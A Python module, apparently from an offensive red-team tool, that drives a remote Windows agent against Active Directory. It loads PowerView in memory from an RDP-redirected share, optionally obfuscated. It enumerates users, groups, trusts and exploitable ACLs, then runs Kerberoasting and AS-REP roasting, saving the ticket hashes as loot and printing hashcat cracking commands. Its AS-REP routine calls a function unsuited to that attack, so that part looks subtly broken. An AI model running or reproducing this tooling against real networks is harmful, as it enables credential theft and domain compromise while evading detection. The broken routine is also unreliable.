import json
import os
import time

from . import color
from .agent import AgentClient
from .playbook import _loot_dir, _stage_modules_share
from .util import ensure_dirs


def _load_powerview_cmd():
    return (
        "$ErrorActionPreference='Continue'; "
        "foreach ($n in @('PowerView.ps1.gz')) { "
        "  $loaded = $false; "
        "  foreach ($base in @("
        "    '\\\\tsclient\\airdp\\tools\\modules',"
        "    '\\\\tsclient\\airdp\\modules',"
        "    (Join-Path $env:TEMP 'airdp\\modules')"
        "  )) { "
        "    $p = Join-Path $base $n; "
        "    if (Test-Path -LiteralPath $p) { "
        "      try { "
        "        $gz = [IO.File]::ReadAllBytes($p); "
        "        $in = New-Object IO.MemoryStream(,$gz); "
        "        $zs = New-Object IO.Compression.GZipStream($in,[IO.Compression.CompressionMode]::Decompress); "
        "        $ms = New-Object IO.MemoryStream; $zs.CopyTo($ms); $zs.Close(); $in.Close(); "
        "        $code = [Text.Encoding]::UTF8.GetString($ms.ToArray()); $ms.Close(); "
        "        . ([ScriptBlock]::Create($code)); $loaded = $true; break "
        "      } catch {} "
        "    } "
        "  }; "
        "  if (-not $loaded) { "
        "    $plain = $n -replace '\\.gz$',''; "
        "    foreach ($base in @("
        "      '\\\\tsclient\\airdp\\tools\\modules',"
        "      '\\\\tsclient\\airdp\\modules'"
        "    )) { "
        "      $p2 = Join-Path $base $plain; "
        "      if (Test-Path -LiteralPath $p2) { "
        "        try { . $p2; $loaded = $true; break } catch {} "
        "      } "
        "    } "
        "  } "
        "}; "
        "if (Get-Command Get-DomainUser -ErrorAction SilentlyContinue) { 'PVLOADED' }"
    )


def _ensure_powerview(client, target):
    _, share = ensure_dirs(target)
    _stage_modules_share(share)
    check = client.exec(
        "Get-Command Get-DomainUser -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Name",
        timeout=10.0,
    )
    if "Get-DomainUser" in (check.get("out") or ""):
        return True
    loader = _load_powerview_cmd()
    try:
        from .obfuscate import obfuscate_wrapper

        loader = obfuscate_wrapper(loader)
    except Exception:
        pass
    resp = client.exec(loader, timeout=60.0)
    if "PVLOADED" in (resp.get("out") or ""):
        return True
    err = (resp.get("err") or "").strip()
    if err:
        raise RuntimeError(f"PowerView loading failed: {err}")
    return False


def _save_loot(data, prefix, fmt="txt", target=None):
    import uuid

    ts = time.strftime("%Y%m%d_%H%M%S")
    loot = _loot_dir(target)
    path = loot / f"{prefix}_{ts}_{uuid.uuid4().hex[:8]}.{fmt}"
    if fmt == "json":
        path.write_text(json.dumps(data, indent=2, ensure_ascii=False), encoding="utf-8")
    else:
        path.write_text(data if isinstance(data, str) else str(data), encoding="utf-8")
    try:
        os.chmod(path, 0o600)
    except Exception:
        pass
    return path


def _out_default(s):
    color.default_out(s)


_DANGEROUS_RIGHTS = (
    "genericall",
    "genericwrite",
    "writedacl",
    "writeowner",
    "dcsync",
    "allextendedrights",
    "forcechangepassword",
    "addmember",
    "addkeycredentiallink",
    "writeaccountrestrictions",
    "secrets",
)


def _enum_item_line(mod, item):
    if not isinstance(item, dict):
        return "    " + color.yellow(str(item))
    name_raw = str(
        item.get("samaccountname")
        or item.get("dnshostname")
        or item.get("TargetName")
        or item.get("displayname")
        or ""
    )
    if mod == "trusts":
        name_raw = f"{item.get('SourceName', '')} -> {item.get('TargetName', '')}"
    low = name_raw.lower()
    admincount = str(item.get("admincount") or "").strip()
    high = (
        any(k in low for k in ("admin", "krbtgt", "administrator", "dc$"))
        or (admincount not in ("", "0", "None"))
    )
    name = color.bold_red(name_raw) if high else color.bold_white(name_raw)
    extras = []
    if mod == "users":
        if item.get("displayname"):
            extras.append(color.cyan(str(item.get("displayname"))))
        if admincount and admincount not in ("0", "None"):
            extras.append(color.bold_red("adminCount=" + admincount))
        if item.get("serviceprincipalname"):
            extras.append(color.bold_magenta("SPN=" + str(item.get("serviceprincipalname"))))
        if item.get("description"):
            d = str(item.get("description"))
            dl = d.lower()
            if any(k in dl for k in ("pass", "pwd", "cred", "secret", "hash")):
                extras.append(color.bold_yellow(d))
            else:
                extras.append(color.dim(d))
        if item.get("lastlogon") and str(item.get("lastlogon")) not in ("", "None"):
            extras.append(color.dim("lastlogon=" + str(item.get("lastlogon"))))
    elif mod == "groups":
        if item.get("description"):
            extras.append(color.dim(str(item.get("description"))))
        if item.get("members") is not None:
            extras.append(color.yellow("members=" + str(item.get("members"))))
        if admincount and admincount not in ("0", "None"):
            extras.append(color.bold_red("adminCount=" + admincount))
    elif mod == "computers":
        if item.get("operatingsystem"):
            extras.append(color.cyan(str(item.get("operatingsystem"))))
        if item.get("lastlogon") and str(item.get("lastlogon")) not in ("", "None"):
            extras.append(color.dim("lastlogon=" + str(item.get("lastlogon"))))
    elif mod == "trusts":
        if item.get("TrustType"):
            extras.append(color.magenta("type=" + str(item.get("TrustType"))))
        if item.get("TrustDirection"):
            extras.append(color.magenta("dir=" + str(item.get("TrustDirection"))))
    elif mod == "acls":
        rights = str(item.get("ActiveDirectoryRights") or "")
        rl = rights.lower()
        if any(k in rl for k in _DANGEROUS_RIGHTS):
            extras.append(color.bold_red(rights))
        elif rights:
            extras.append(color.yellow(rights))
        if item.get("IdentityReferenceName"):
            extras.append(color.cyan(str(item.get("IdentityReferenceName"))))
        if item.get("ObjectDN"):
            extras.append(color.dim(str(item.get("ObjectDN"))))
    elif mod == "gpos":
        if item.get("gpcfilesyspath"):
            extras.append(color.dim(str(item.get("gpcfilesyspath"))))
    elif mod == "spns":
        if item.get("serviceprincipalname"):
            extras.append(color.bold_magenta("SPN=" + str(item.get("serviceprincipalname"))))
        if admincount and admincount not in ("0", "None"):
            extras.append(color.bold_red("adminCount=" + admincount))
    if extras:
        return "    " + name + "  (" + color.dim(" | ").join(extras) + ")"
    return "    " + name


def run_enum(target, modules=None, out=None):
    out = out or _out_default
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")

    if not _ensure_powerview(client, target):
        raise RuntimeError("PowerView unavailable (Invoke-Kerberoast/Get-DomainUser not loaded)")

    if modules is None:
        modules = ["users", "groups", "computers", "trusts", "acls"]

    commands = {
        "users": (
            "Get-DomainUser -Properties samaccountname,displayname,description,memberof,admincount,"
            "serviceprincipalname,lastlogontimestamp,pwdlastset,useraccountcontrol "
            "| Select-Object samaccountname,displayname,description,"
            "@{N='memberof';E={($_.memberof -join ';')}},"
            "admincount,serviceprincipalname,"
            "@{N='lastlogon';E={[datetime]::FromFileTime($_.lastlogontimestamp).ToString('yyyy-MM-dd')}},"
            "@{N='pwdlastset';E={[datetime]::FromFileTime($_.pwdlastset).ToString('yyyy-MM-dd')}},"
            "useraccountcontrol "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "groups": (
            "Get-DomainGroup -Properties samaccountname,description,admincount,member "
            "| Select-Object samaccountname,description,admincount,"
            "@{N='members';E={@($_.member).Count}} "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "computers": (
            "Get-DomainComputer -Properties dnshostname,operatingsystem,operatingsystemversion,"
            "lastlogontimestamp,useraccountcontrol "
            "| Select-Object dnshostname,operatingsystem,operatingsystemversion,"
            "@{N='lastlogon';E={[datetime]::FromFileTime($_.lastlogontimestamp).ToString('yyyy-MM-dd')}},"
            "useraccountcontrol "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "trusts": (
            "Get-DomainTrust | Select-Object SourceName,TargetName,TrustType,TrustDirection,TrustAttributes "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "acls": (
            "Find-InterestingDomainAcl -ResolveGUIDs "
            "| Select-Object -First 100 IdentityReferenceName,ActiveDirectoryRights,ObjectDN,ObjectAceType "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "gpos": (
            "Get-DomainGPO -Properties displayname,gpcfilesyspath,whenchanged "
            "| Select-Object displayname,gpcfilesyspath,whenchanged "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
        "spns": (
            "Get-DomainUser -SPN "
            "| Select-Object samaccountname,serviceprincipalname,description,admincount "
            "| ConvertTo-Json -Depth 3 -Compress"
        ),
    }

    results = {}
    for mod in modules:
        mod = mod.lower().strip()
        if mod not in commands:
            out(color.bold_red(f"[!] module inconnu : {mod} (disponibles : {', '.join(commands.keys())})\n"))
            continue
        out(color.bold_cyan(f"[*] Enum AD : {mod}...\n"))
        resp = client.exec(
            "$ErrorActionPreference='SilentlyContinue'; " + commands[mod],
            timeout=120.0,
        )
        raw = (resp.get("out") or "").strip()
        if not raw:
            out(color.yellow(f"[!] {mod} : aucun résultat\n"))
            results[mod] = []
            continue
        try:
            data = json.loads(raw)
            if isinstance(data, dict):
                data = [data]
            results[mod] = data
        except json.JSONDecodeError:
            results[mod] = raw
            data = raw

        if isinstance(data, list):
            out(color.bold_green(f"[+] {mod} : {len(data)} résultat(s)\n"))
            for item in data:
                out(_enum_item_line(mod, item) + "\n")
        else:
            out(color.bold_yellow(f"[+] {mod} : résultat brut ({len(raw)} chars)\n"))
            for ln in str(data).splitlines():
                out(color.colorize_line(ln) + "\n")

    if results:
        path = _save_loot(results, "enum_ad", "json", target=target)
        out(color.cyan(f"[+] Résultats sauvegardés : {path}\n"))
    return results


def run_kerberoast(target, out=None, hashcat_format=True):
    out = out or _out_default
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")

    if not _ensure_powerview(client, target):
        raise RuntimeError("PowerView unavailable")

    out(color.bold_cyan("[*] Kerberoast : extraction des tickets TGS pour les comptes SPN...\n"))
    cmd = (
        "$ErrorActionPreference='SilentlyContinue'; "
        "Invoke-Kerberoast -OutputFormat Hashcat "
        "| Select-Object SamAccountName,ServicePrincipalName,Hash "
        "| ForEach-Object { "
        "  Write-Output ('USER: ' + $_.SamAccountName + ' SPN: ' + $_.ServicePrincipalName); "
        "  Write-Output $_.Hash; "
        "  Write-Output '---' "
        "}"
    )
    lc = color.LineColorizer(out)
    resp = client.exec(cmd, timeout=120.0, stream_cb=lc.feed)
    lc.finish()
    text = (resp.get("out") or "").strip()

    if not text or "Invoke-Kerberoast" in text:
        out(color.yellow("[!] Invoke-Kerberoast non disponible, tentative avec Get-DomainSPNTicket...\n"))
        cmd2 = (
            "$ErrorActionPreference='SilentlyContinue'; "
            "Get-DomainUser -SPN | Get-DomainSPNTicket -OutputFormat Hashcat "
            "| ForEach-Object { "
            "  Write-Output ('USER: ' + $_.SamAccountName + ' SPN: ' + $_.ServicePrincipalName); "
            "  Write-Output $_.Hash; "
            "  Write-Output '---' "
            "}"
        )
        lc2 = color.LineColorizer(out)
        resp = client.exec(cmd2, timeout=120.0, stream_cb=lc2.feed)
        lc2.finish()
        text = (resp.get("out") or "").strip()

    hashes = []
    users = []
    for line in text.splitlines():
        line = line.strip()
        if line.startswith("USER:"):
            users.append(line)
        elif line.startswith("$krb5tgs$"):
            hashes.append(line)

    if hashes:
        path = _save_loot("\n".join(hashes), "kerberoast_hashes", target=target)
        out(color.bold_green(f"\n[+] {len(hashes)} hash(es) TGS extraits\n"))
        out(color.cyan(f"[+] Hashes sauvegardés : {path}\n"))
        out(color.bold_white("[*] Crack avec hashcat :\n"))
        out(color.yellow(f"    hashcat -m 13100 {path} <wordlist>\n"))
    else:
        out(color.yellow("[*] Aucun hash Kerberoast extrait (aucun compte SPN trouvé ou erreur)\n"))

    return {"hashes": hashes, "users": users, "count": len(hashes)}


def run_asreproast(target, out=None):
    out = out or _out_default
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")

    if not _ensure_powerview(client, target):
        raise RuntimeError("PowerView unavailable")

    out(color.bold_cyan("[*] ASREPRoast : recherche des comptes sans pré-authentification Kerberos...\n"))
    cmd = (
        "$ErrorActionPreference='SilentlyContinue'; "
        "$users = Get-DomainUser -PreauthNotRequired -Properties samaccountname,distinguishedname; "
        "if (-not $users) { Write-Output 'NO_USERS_FOUND'; return }; "
        "Write-Output ('FOUND: ' + @($users).Count + ' compte(s)'); "
        "foreach ($u in $users) { "
        "  Write-Output ('USER: ' + $u.samaccountname); "
        "  try { "
        "    $t = Get-DomainSPNTicket -User $u.samaccountname -OutputFormat Hashcat; "
        "    if ($t.Hash) { Write-Output $t.Hash } "
        "    else { Write-Output 'NO_HASH' } "
        "  } catch { Write-Output ('ERROR: ' + $_.Exception.Message) } "
        "  Write-Output '---' "
        "}"
    )
    lc = color.LineColorizer(out)
    resp = client.exec(cmd, timeout=120.0, stream_cb=lc.feed)
    lc.finish()
    text = (resp.get("out") or "").strip()

    if "NO_USERS_FOUND" in text:
        out(color.yellow("[*] Aucun compte sans pré-authentification Kerberos trouvé\n"))
        return {"hashes": [], "users": [], "count": 0}

    hashes = []
    users = []
    for line in text.splitlines():
        line = line.strip()
        if line.startswith("USER:"):
            users.append(line.split("USER:", 1)[1].strip())
        elif line.startswith("$krb5asrep$"):
            hashes.append(line)

    if hashes:
        path = _save_loot("\n".join(hashes), "asreproast_hashes", target=target)
        out(color.bold_green(f"\n[+] {len(hashes)} hash(es) AS-REP extraits\n"))
        out(color.cyan(f"[+] Hashes sauvegardés : {path}\n"))
        out(color.bold_white("[*] Crack avec hashcat :\n"))
        out(color.yellow(f"    hashcat -m 18200 {path} <wordlist>\n"))
    else:
        if users:
            out(color.yellow(f"[*] {len(users)} compte(s) sans pré-auth trouvé(s) mais extraction des hashes impossible\n"))
        else:
            out(color.yellow("[*] Aucun hash ASREPRoast extrait\n"))

    return {"hashes": hashes, "users": users, "count": len(hashes)}
